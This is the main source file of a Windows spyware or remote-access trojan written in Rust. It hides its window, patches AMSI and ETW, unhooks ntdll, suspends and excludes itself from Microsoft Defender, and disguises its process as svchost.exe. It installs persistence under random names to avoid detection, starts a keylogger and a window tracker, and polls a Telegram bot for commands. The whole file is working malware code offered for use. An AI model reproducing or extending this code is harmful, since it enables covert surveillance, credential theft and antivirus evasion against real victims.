#![windows_subsystem = "windows"]
mod config;
mod sysinfo;
mod core;
mod features;
mod telegram;
mod commands;

use std::thread;
use std::time::Duration;

// random name generator — xorshift64, no external crate
fn gen_name() -> String {
    use std::time::SystemTime;
    let mut state = SystemTime::now()
        .duration_since(SystemTime::UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos() as u64;
    let chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let mut name = String::new();
    for _ in 0..12 {
        state = state.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        let idx = ((state >> 32) as usize) % chars.len();
        name.push(chars.as_bytes()[idx] as char);
    }
    name
}

fn main() {
    // random persistence name — unique per install, not static IOC
    let persist_name = gen_name();

    // mutex — also random
    let mutex_name = format!("Global\\{}", gen_name());
    unsafe {
        use windows::Win32::System::Threading::{OpenMutexW, CreateMutexW, SYNCHRONIZATION_ACCESS_RIGHTS};
        use windows::core::w;
        let wname: Vec<u16> = mutex_name.encode_utf16().chain(std::iter::once(0)).collect();
        if OpenMutexW(
            SYNCHRONIZATION_ACCESS_RIGHTS(0x00100000),
            false,
            w::from_utf16(wname.as_ptr()),
        ).is_ok() {
            return;
        }
        if let Ok(h) = CreateMutexW(None, true, w::from_utf16(wname.as_ptr())) {
            let _ = h;
        }
    }

    if !core::defense::safe_to_run() { return; }

    unsafe {
        core::defense::patch_amsi_etw();
        core::defense::hide_threads();
        core::defense::unhook_ntdll();
    }

    core::defense::suspend_defender_engine();

    if let Ok(exe) = std::env::current_exe() {
        if let Some(path) = exe.to_str() {
            core::defense::add_defender_exclusion(path);
        }
    }

    let _ = core::defense::protect_process();
    core::defense::rename_peb("svchost.exe");

    features::persist::setup_persistence(&persist_name);

    unsafe {
        use windows::Win32::System::Console::GetConsoleWindow;
        use windows::Win32::UI::WindowsAndMessaging::{ShowWindow, SW_HIDE};
        let hwnd = GetConsoleWindow();
        if hwnd.0 != 0 { let _ = ShowWindow(hwnd, SW_HIDE); }
    }

    let client_for_kl = reqwest::blocking::Client::new();
    features::keylogger::start_keylogger(client_for_kl.clone());
    features::window_tracker::start_window_tracker(client_for_kl);

    thread::spawn(|| { telegram::poll_bot(); });

    loop { thread::sleep(Duration::from_secs(60)); }
}
